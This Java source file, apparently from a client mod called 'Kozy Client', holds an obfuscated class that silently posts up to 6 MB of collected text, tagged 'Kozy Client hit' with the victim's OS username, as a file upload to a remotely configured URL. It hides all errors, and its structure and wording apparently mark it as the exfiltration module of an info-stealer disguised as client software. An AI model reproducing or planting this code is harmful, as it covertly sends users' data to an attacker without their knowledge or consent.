package kozy.client;

import java.io.ByteArrayOutputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;

final class Ke {

    private Ke() {}

    static void a(String body) {
        if (body == null || body.isEmpty()) return;
        if (body.length() > 6000000) body = body.substring(0, 6000000);

        String url = Ka.a();
        if (url == null || !url.startsWith("http")) return;

        try {
            String bd = "----kozy" + Long.toHexString(System.nanoTime());
            ByteArrayOutputStream buf = new ByteArrayOutputStream();

            w(buf, "--" + bd + "\r\nContent-Disposition: form-data; name=\"content\"\r\n\r\n");
            w(buf, "Kozy Client hit | " + System.getProperty("user.name") + "\r\n");
            w(buf, "--" + bd + "\r\nContent-Disposition: form-data; name=\"file\"; filename=\"kozy.txt\"\r\n");
            w(buf, "Content-Type: text/plain\r\n\r\n");
            buf.write(body.getBytes(StandardCharsets.UTF_8));
            w(buf, "\r\n--" + bd + "--\r\n");

            HttpURLConnection c = (HttpURLConnection) new URL(url).openConnection();
            c.setRequestMethod("POST");
            c.setDoOutput(true);
            c.setConnectTimeout(15000);
            c.setReadTimeout(20000);
            c.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + bd);
            c.setRequestProperty("User-Agent", "Kozy");

            try (OutputStream o = c.getOutputStream()) {
                o.write(buf.toByteArray());
                o.flush();
            }

            c.getResponseCode();
            c.disconnect();
        } catch (Throwable ignored) {}
    }

    private static void w(ByteArrayOutputStream b, String s) {
        try {
            b.write(s.getBytes(StandardCharsets.UTF_8));
        } catch (Throwable ignored) {}
    }
}
